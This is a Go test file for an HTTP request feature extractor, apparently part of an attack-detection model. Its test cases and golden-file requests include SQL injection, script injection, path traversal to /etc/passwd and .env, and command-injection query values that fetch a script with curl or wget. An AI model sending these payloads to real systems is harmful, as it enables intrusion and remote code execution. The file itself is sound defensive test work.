package features

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"math"
	"os"
	"slices"
	"testing"
)

var update = flag.Bool("update", false, "rewrite the golden files in testdata/")

func TestNames(t *testing.T) {
	got := Names()
	if len(got) != 37 {
		t.Errorf("len(Names()) = %d, want 37 (section 6 of the P2 plan)", len(got))
	}
	seen := map[string]bool{}
	for _, name := range got {
		if seen[name] {
			t.Errorf("duplicate feature name %q", name)
		}
		seen[name] = true
	}
	got[0] = "changed"
	if Names()[0] == "changed" {
		t.Error("Names returned the package's own slice; callers could change it")
	}
}

// feature returns one named feature of a request's vector.
func feature(t *testing.T, name, method, path, query string) float64 {
	t.Helper()
	i := slices.Index(names, name)
	if i < 0 {
		t.Fatalf("no feature named %q", name)
	}
	return Extract(method, path, query)[i]
}

func TestFeatures(t *testing.T) {
	tests := []struct {
		feature, method, path, query string
		want                         float64
	}{
		{"path_len", "GET", "/a%20b", "", 6},
		{"query_len", "GET", "/", "id=7", 4},
		{"path_depth", "GET", "/a//b/", "", 2},
		{"path_depth", "GET", "/", "", 0},
		{"param_count", "GET", "/", "a=1&&b=2&", 2},
		{"max_value_len", "GET", "/", "a=1&b=%27or%271", 5},
		{"max_value_len", "GET", "/", "<script>", 8},
		{"pct_count", "GET", "/a%20b", "q=%27", 2},
		{"double_enc_count", "GET", "/", "q=%2527", 1},
		{"bad_escape_count", "GET", "/100%", "q=%zz", 2},
		{"non_ascii_count", "GET", "/", "B1=A%F1adir", 1},
		{"digit_ratio", "GET", "/", "id=12", 2.0 / 6},
		{"upper_ratio", "GET", "/AB", "", 2.0 / 3},
		{"special_ratio", "GET", "/a", "", 0.5},
		{"digit_ratio", "GET", "", "", 0},
		{"n_squote", "GET", "/", "q=%27or%271", 2},
		{"n_lt", "GET", "/", "q=%3Cscript%3E", 1},
		{"n_percent", "GET", "/", "q=%2527", 1},
		{"query_entropy", "GET", "/", "aaaa", 0},
		{"query_entropy", "GET", "/", "abcd", 2},
		{"path_entropy", "GET", "/ab/", "", 1.5},
		{"kw_sql", "GET", "/", "id=1+UNION+SELECT+1--", 3},
		{"kw_sql", "GET", "/", "q=x'+or+1=1", 1},
		{"kw_xss", "GET", "/", "q=%3CScRiPt%3E", 1},
		{"kw_traversal", "GET", "/../../etc/passwd", "", 3},
		{"kw_cmd", "GET", "/cgi-bin/x", "c=%24(wget+x)", 2},
		{"method_get", "GET", "/", "", 1},
		{"method_other", "get", "/", "", 1},
		{"method_other", "", "/", "", 1},
		{"method_delete", "DELETE", "/", "", 1},
		{"path_suspicious_ext", "GET", "/backup/site.SQL", "", 1},
		{"path_suspicious_ext", "GET", "/site.sql/", "", 0},
		{"path_suspicious_ext", "GET", "/index.jsp", "", 0},
		{"path_dotfile", "GET", "/.git/config", "", 1},
		{"path_dotfile", "GET", "/a/../b", "", 0},
	}

	for _, tt := range tests {
		t.Run(fmt.Sprintf("%s %s?%s", tt.feature, tt.path, tt.query), func(t *testing.T) {
			got := feature(t, tt.feature, tt.method, tt.path, tt.query)
			if math.IsNaN(got) || math.Abs(got-tt.want) > 1e-9 {
				t.Errorf("%s = %v, want %v", tt.feature, got, tt.want)
			}
		})
	}
}

// requests are invented, one per attack class plus benign ones; the golden
// file holds their vectors by feature name.
var requests = []struct{ method, path, query string }{
	{"GET", "/shop/index.jsp", ""},
	{"GET", "/shop/catalog/item.jsp", "id=7&lang=en"},
	{"POST", "/shop/cart/add.jsp", ""},
	{"GET", "/shop/catalog/item.jsp", "id=7%27%20OR%20%271%27%3D%271&lang=en"},
	{"GET", "/shop/search.jsp", "q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"},
	{"GET", "/shop/../../etc/passwd", ""},
	{"GET", "/shop/item.jsp", "id=sel%2565ct"},
	{"get", "/.env", ""},
	{"GET", "/backup/db.sql.gz", ""},
	{"GET", "/cgi-bin/run", "c=%24(curl+http%3A%2F%2Fx%2Fs.sh)"},
	{"PUT", "/shop/a%zz", "B1=A%F1adir"},
}

func TestGolden(t *testing.T) {
	var out []map[string]float64
	for _, r := range requests {
		v := Extract(r.method, r.path, r.query)
		m := map[string]float64{}
		for i, name := range names {
			m[name] = math.Round(v[i]*1e6) / 1e6
		}
		out = append(out, m)
	}
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetIndent("", "  ")
	if err := enc.Encode(out); err != nil {
		t.Fatal(err)
	}
	const golden = "testdata/vectors.golden.json"
	if *update {
		if err := os.WriteFile(golden, buf.Bytes(), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, err := os.ReadFile(golden)
	if err != nil {
		t.Fatalf("%v (run the test with -update to create it)", err)
	}
	if !bytes.Equal(buf.Bytes(), want) {
		t.Errorf("the vectors differ from %s: if intended, bump SchemaVersion, run with -update and review the diff", golden)
	}
}

func TestVectorShape(t *testing.T) {
	for _, r := range requests {
		a := Extract(r.method, r.path, r.query)
		b := Extract(r.method, r.path, r.query)
		if len(a) != len(names) {
			t.Errorf("%s %s?%s: %d values, want %d", r.method, r.path, r.query, len(a), len(names))
		}
		if !slices.Equal(a, b) {
			t.Errorf("%s %s?%s: two calls gave different vectors", r.method, r.path, r.query)
		}
		for i, x := range a {
			if math.IsNaN(x) || math.IsInf(x, 0) {
				t.Errorf("%s %s?%s: %s = %v", r.method, r.path, r.query, names[i], x)
			}
		}
	}
}
